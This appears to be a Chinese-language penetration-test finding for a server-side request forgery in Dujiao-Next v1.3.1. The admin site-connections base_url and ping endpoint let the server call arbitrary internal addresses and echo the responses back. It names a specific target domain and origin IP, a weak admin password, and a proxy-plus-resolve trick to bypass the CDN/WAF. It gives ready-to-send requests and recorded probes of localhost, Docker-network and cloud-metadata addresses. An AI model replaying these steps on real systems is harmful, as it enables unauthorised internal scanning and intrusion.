# Dujiao-Next v1.3.1 site-connections.base_url 服务端请求伪造（带报错 oracle）

## 原理
超管接口 `/api/v1/admin/site-connections` 允许创建"上游站点连接"，`base_url` 完全用户可控，且后端不做任何 host/协议校验。创建后 `POST /api/v1/admin/site-connections/<id>/ping` 会让服务端向 `<base_url>/api/v1/upstream/ping` 拼接式发起出站 POST（带 HMAC 签名头）。请求失败时，错误原文把上游的状态码与响应体**全量回显**给调用者，构成带报错 oracle 的 SSRF：可用于内网端口/服务存活探测、指纹识别（nginx 404 HTML / Go 404 page not found / 401 invalid_signature 等原文均可读）。

## 前置条件
- 超管 JWT：弱口令 admin/admin666 登录 `/api/v1/admin/login`（或伪造 token，见相关 finding）。
- 直连源站：`curl --socks5 127.0.0.1:7891 --resolve faka.005077.xyz:443:173.249.200.229`（走代理 + 源站 IP 直连，绕 CDN/WAF）。
- 离线源码 dujiao-next-1.3.1 可对照路由定位。

## 复现步骤

### 1) 创建连接（api_secret 必传，否则签名坏）
```
POST /api/v1/admin/site-connections
Authorization: Bearer <admin JWT>
Content-Type: application/json

{"name":"x","base_url":"http://127.0.0.1:8080","api_key":"<64hex>","api_secret":"<64hex>","protocol":"dujiao-next"}
```
- 预期：200，`data.id` 返回连接 id（实测 663）。
- PUT 任意改 base_url；GET 回读确认持久化。

### 2) 触发出站（ping）
```
POST /api/v1/admin/site-connections/663/ping
Authorization: Bearer <admin JWT>
```
- 预期：500，错误原文包含上游状态码 + 响应体。

## 实测判据（2026-11-14，经 socks5 源站直连，curl --http1.1）
- `base_url=http://127.0.0.1:8080`（本机 Go API）→ 500 `upstream responded with status 401 (invalid_signature): signature verification failed` T:1.96 —— 出站成立且原文回显。
- `http://127.0.0.1/`（面板 nginx）→ 500，msg 含完整 nginx 404 HTML，T:6.18 —— 可读 HTML 正文，指纹 nginx。
- `http://172.17.0.1:8081/`（Docker 网关侧服务）→ 500 `upstream responded with status 404: 404 page not found` T:2.10 —— 内网/Docker 网段可达，Go 服务指纹。
- `http://169.254.169.254/hetzner/v1/metadata` → `context deadline exceeded`，T:18.02 —— 云元数据链路被防火墙过滤（同构 127.0.0.1 请求 2s 内返回，非代理/网络问题）。

## 失败常见原因
- 新建连接返回 `connection_invalid`：多半是漏传 `api_secret`（为空则不更新，导致 ping 签名坏）。api_key/api_secret 传任意 64hex 即可。
- 目标是 169.254.*：本环境被出站过滤，等满 ~18s 超时是特征，不要误判成目标不可达。
- 请求被 WAF/CDN 拦：务必 `--resolve` 直连源站 IP。
- 回显体较长时仍全量包在 msg 里，nginx HTML 可完整读取。